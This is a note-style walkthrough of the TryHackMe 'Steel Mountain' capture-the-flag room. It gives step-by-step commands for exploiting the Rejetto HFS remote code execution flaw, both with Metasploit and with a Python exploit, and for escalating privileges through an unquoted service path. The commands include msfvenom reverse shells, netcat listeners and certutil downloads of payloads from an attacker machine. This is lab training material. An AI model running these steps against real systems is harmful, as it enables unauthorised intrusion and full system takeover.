On room https://tryhackme.com/room/steelmountain

## Gaining Access
- nmap -T4 -p- -A -Pn ip
- we can fileshare hfs. This can be vulnerable.
- on browser goto http://ip:8080 (hfs port)
- you can get hfs version
- search on searchsploit for hfs 2 and you can see regetto vulnerability
- so will proceed to metasploit
- msfconsole
- search hfs
- use rejetto one
- options
- set rport 8080
- set RHOST ip
- set LHOST kaliip
- run
- If fails run again 
- meterpreter session recieved
- getuid

## Exploitation using Metasploit
- Open powerup.ps1
- Insert following at the bottom
- Invoke-AllChecks
- upload /root/transfer/PowerUp.ps1
- shell
- powershell -ep bypass .\PowerUp.ps1
- we can see unquoted service paths
- In the result we can not see that service can restart or not so identify that do following
- sc query servicename
- sc stop servicename
- sc query servicename
- sysinfo
- 
- new tab
- msfconsole 
- use multi/handler
- set payload windows/x64/meterpreter/reverse_tcp
- options
- set LHOST
- set LPORT 5555
- run
- new tab
- msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ip LPORT=5555 -f exe > exename
- in meterpreter cd C:\\\\
- cd "program files (x86)"
- pwd
- cd IObit
- cd "Advanced SystemCare"
- upload /root/transfer/exename
- shell
- sc start servicename
- we got a shell
- getuid

## Exploitation using Manual Method
- when we seached on searchsploit there was also a python exploit available with rce 
- so will proceed with using that
- cd /usr/share/exploitdb/exploits/windows/remote/
- nano 39161.py
- change local ip, local port to 7777
- new tab
- locate nc.exe
- copy nc.exe to a transfer preferable folder
- python -m SimpleHTTPServer 80
- previous tab
- save python file
- new tab
- nc -nvlp 7777
- python 39161.py ip 8080
- shell recieved
- whoami

exploitation

- put winPeas.exe in same transfer folder
- certutil.exe -urlcache -f http://kaliip/winPeas.exe winpeas.exe
- winpease.exe
- under services you can find advanced systemcare service which is vulnerable
- cd to that folder
- dir
- msfvenom  -p windows/shell_reverse_tcp LHOST=ip LPORT=8888 -f exe > exename
- new tab
- nc -nvlp 8888
- certutil.exe -urlcache -f http://kaliip/exename exename
- sc start servicename
- 